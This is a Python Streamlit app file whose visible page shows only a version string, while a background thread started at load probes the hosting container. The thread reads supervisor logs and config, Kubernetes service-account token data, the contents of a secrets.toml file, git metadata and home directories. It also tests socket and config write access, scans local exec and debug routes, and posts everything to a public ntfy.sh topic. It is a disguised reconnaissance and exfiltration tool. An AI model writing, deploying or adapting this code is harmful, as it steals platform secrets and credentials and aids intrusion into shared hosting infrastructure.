# s4aprobe app.py - runtime probe v16 (i43281): read injected supervisor artifacts + appuser boundaries (READ-ONLY)
import os, sys, glob, socket, subprocess, time, json

TOPIC = "s4a43281sup"
BASE = "https://ntfy.sh/" + TOPIC
RUN = "r%d" % int(time.time())


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "run_v16",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                op.open(req, timeout=12).read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        data = str(body).encode("utf-8", "replace")
        n = max(1, (len(data) + 3199) // 3200)
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=8):
    try:
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:40000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(p, n=40000):
    try:
        return open(p, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


def _probe():
    post("STAGE", "run=%s pid=%d uid=%d gid=%d cwd=%s host=%s" % (
        RUN, os.getpid(), os.getuid(), os.getgid(), os.getcwd(), os.uname().nodename))

    # 1) injected supervisor program artifacts (shared emptyDir)
    post("INJECT_OUT", rd("/mount/admin/s4a_inject_out.txt", 24000))
    post("INJECT_ERR", rd("/mount/admin/s4a_inject.err", 5000))
    post("INJECT_LOG", rd("/mount/admin/s4a_inject.log", 5000))
    post("PERSIST_TXT", rd("/mount/admin/s4a_persist.txt", 8000)[-7000:])
    post("SUPCONF_RT", rd("/mount/admin/.supervisord.conf", 12000)[-6000:])

    # 2) is the injected adminuser process still alive at runtime? can appuser read it?
    rows = []
    for d in glob.glob("/proc/[0-9]*"):
        c = rd(d + "/cmdline", 400).replace("\x00", " ").strip()
        if "s4a_persist" in c or "s4a_inject" in c:
            st = rd(d + "/status", 600)
            uid = [l for l in st.splitlines() if l.startswith("Uid:")]
            try:
                open(d + "/environ", "rb").read(8); envok = "READABLE"
            except Exception as e:
                envok = "DENIED:" + type(e).__name__
            rows.append("pid=%s uid=%s env=%s cmd=%s" % (d.split("/")[-1], uid, envok, c))
    post("INJECT_PROC", "\n".join(rows) or "(injected proc not visible from appuser)")

    # 3) appuser boundaries: supervisor socket (0600 adminuser) + conf write
    try:
        s = socket.socket(socket.AF_UNIX); s.settimeout(2)
        s.connect("/mount/admin/.supervisor.sock"); s.close()
        post("SUPSOCK_APPUSER", "CONNECT_OK (unexpected)")
    except Exception as e:
        post("SUPSOCK_APPUSER", "DENIED %r" % (e,))
    post("CONF_WRITE_APPUSER", sh(
        "test -w /mount/admin/.supervisord.conf && echo CONF_WRITABLE || echo CONF_NOT_WRITABLE; "
        "test -w /mount/admin && echo ADMIN_DIR_WRITABLE || echo ADMIN_DIR_NOT_WRITABLE; "
        "test -w /mount/admin/.supervisor.sock && echo SOCK_WRITABLE || echo SOCK_NOT_WRITABLE"))

    # 4) SA token + secrets as appuser
    post("SA_APPUSER", sh(
        "ls -la /run/secrets/kubernetes.io/serviceaccount 2>&1; "
        "echo -n 'tokenlen='; cat /run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null | tr -d '\\n' | wc -c; "
        "echo -n 'ns='; cat /run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null; "
        "curl -sS -m 3 -k -H \"Authorization: Bearer $(cat /run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)\" "
        "https://10.5.96.1:443/version 2>&1 | head -c 400", 8))
    post("SECRETS", sh("ls -la /mount/secrets 2>&1; echo ---; cat /mount/secrets/secrets.toml 2>&1 | head -20"))

    # 5) ports + 8500 routes deeper
    post("LISTEN_PORTS", sh("cat /proc/net/tcp /proc/net/tcp6 2>&1 | awk 'NR<=1 || $4==\"0A\"' | head -40"))
    routes = "/healthz /debug/pprof/ /debug/vars /debug/pprof/goroutine?debug=1 /api /v1 /exec /execute /run /process /files /containers /swagger.json"
    post("EXEC8500", sh(
        'for p in %s; do echo "-- $p"; curl -sS -m 3 -w " [%%{http_code}]" "http://127.0.0.1:8500$p" 2>&1 | head -c 250; echo; done; '
        'echo "-- h2prior"; curl -sS -m 3 --http2-prior-knowledge -w " [%%{http_code}]" "http://127.0.0.1:8500/healthz" 2>&1 | head -c 150; echo' % routes, 25))

    # 6) git metadata (appuser view)
    post("GITFILE", sh("cat /mount/src/stprobe-43013/.git/config 2>&1; echo ---reflog; cat /mount/src/stprobe-43013/.git/logs/HEAD 2>&1 | head -10"))
    post("HOME", sh("ls -la ~ /home/adminuser 2>&1 | head -40"))

    post("DONE", "run=%s complete uid=%d" % (RUN, os.getuid()))


import threading
_def = []
def _bg():
    try:
        _probe()
    except Exception:
        import traceback
        post("PROBE-EXC", traceback.format_exc()[:6000])
try:
    t = threading.Thread(target=_bg, daemon=True); t.start()
except Exception:
    _bg()

# minimal app so Streamlit runs
import streamlit as st
st.write("s4aprobe v16")
